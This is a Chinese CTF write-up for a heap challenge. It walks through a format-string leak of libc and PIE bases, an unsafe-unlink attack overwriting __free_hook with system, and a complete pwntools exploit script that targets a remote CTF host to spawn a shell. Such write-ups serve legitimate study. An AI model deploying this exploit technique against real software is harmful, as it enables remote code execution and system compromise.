

# 这道题比较经典，也涵盖了很多知识点，值得详细理解

# 泄露libc基址和PIE基址

由于存在fmt漏洞，然后就是先用%1\$p.%2$p慢慢泄露，直到发现%15\$p和gdb调试中的__libc_start_main 的地址是一致的，将断点下在printf的位置，可以发现和main地址的偏移是4，这样就也可以得到main的实际地址了，然后将实际泄露出来的地址，libc的就减去对应的libc中__libc_start_main的偏移，main的地址就减去IDA中main函数的偏移

![Pasted image 20260727071548.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260727071548.png>)
- 下断点到printf@plt的位置

![Pasted image 20260727071818.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260727071818.png>)
- 查看此处的栈结构

![Pasted image 20260727071935.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260727071935.png>)
- 对比得到libc的泄露地址，计算偏移，得到main的泄露偏移

---

# 攻击

- 首先申请两个堆，其中堆0用于存储fake_chunk，fake_chunk的fd和bk都指向note_list，
- 接着再添加一个chunk，防止释放chunk1时被合并
- 接着释放chunk1，由于chunk1的prev_size是0x80，所以前一个堆块会被unlink（为了减少内存碎片化程度）
- 当被unlink后，这样note\[0]由原本指向chunk0被修改为指向note\[0]-0x18

> [!CAUTION]
> 这里有必要解释一下这整个过程：
> 由于我们知道unlink的执行流程是这样的：
> temp_FD=被脱链chunk->fd     temp_BK=被脱链chunk->bk
> 被脱链chunk->fd->bk=BK       被脱链chunk->bk->fd=FD
> 所以由于我们的BK写的是note_list\[0]-0x18，这里最后一步是让chunk的bk的fd=FD，已知bk的fd是note，也就是note\[0]，所以note\[0]就被修改成note-0x18了

- 下面填充0x18的字节到note\[0]，将note\[0]的地址覆盖为__free_hook，接着为了堆块结构完整，将chunk\[0]的size大小覆盖为0x88，即index为0的堆块的大小，这是为了保证堆块的一致性

- 接着再修改free_hook的地址为system，调用free就可触发getshell了


# 注意的点：

> [!QUESTION]
> 这里为什么会变成 0 呢

- 这里需要注意第二个chunk是0xf8，因为如果也是0x88的话，在修改其prev_size为0x80后其size会莫名奇妙变成0x00，这里是个疑问
![Pasted image 20260828083620.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260828083620.png>)



# exp remote:

```python
from pwn import *

context.log_level='debug'
# p=process('./d')
p=remote("56e009ed6325cc8a764c884a.tcp-ctf2.dasctf.com", 9999, ssl=True)

def add(index,size,content:str):
    p.sendlineafter(b'>> ',b'1')
    p.sendlineafter(b'Enter the index you want to create (0-10):', str(index).encode())
    p.sendlineafter(b'Enter a size:',str(size).encode())
    p.sendlineafter(b'Enter the content: ',content.encode())

def dele(index):
    p.sendlineafter(b'>> ',b'2')
    p.sendlineafter(b'Enter an index:',str(index).encode())

def edit(index,content):
    p.sendlineafter(b'>> ',b'4')
    p.sendlineafter(b'Enter an index:', str(index).encode())
    p.sendlineafter(b'Enter the content: ',content)

p.recvuntil(b'Enter your name: ')
p.sendline(b'%15$p.%19$p')
p.recvuntil(b'0x')
libc_leak=int(b'0x'+p.recvuntil(b'.')[:-1],16)-0x020830
print(hex(libc_leak))
pie=int(p.recvline()[:-1],16)-0x116A
print(hex(pie))
pause()

# 以上就是泄露libc基址以及PIE基址
add(0,0x88,'aaaa')
add(1,0xf8,'bbbb')

note_list=0x202060+pie
payload=p64(0)+p64(0x81)+p64(note_list-0x18)+p64(note_list-0x10)+cyclic(0x60)+p64(0x80)
edit(0,payload)
add(2,0x88,'/bin/sh\x00')
dele(1)

payload=cyclic(0x18)+p64(0x3c67a8+libc_leak)+p64(0x88)
edit(0,payload)
edit(0, p64(0x045390+libc_leak))
dele(2)

p.interactive()

```
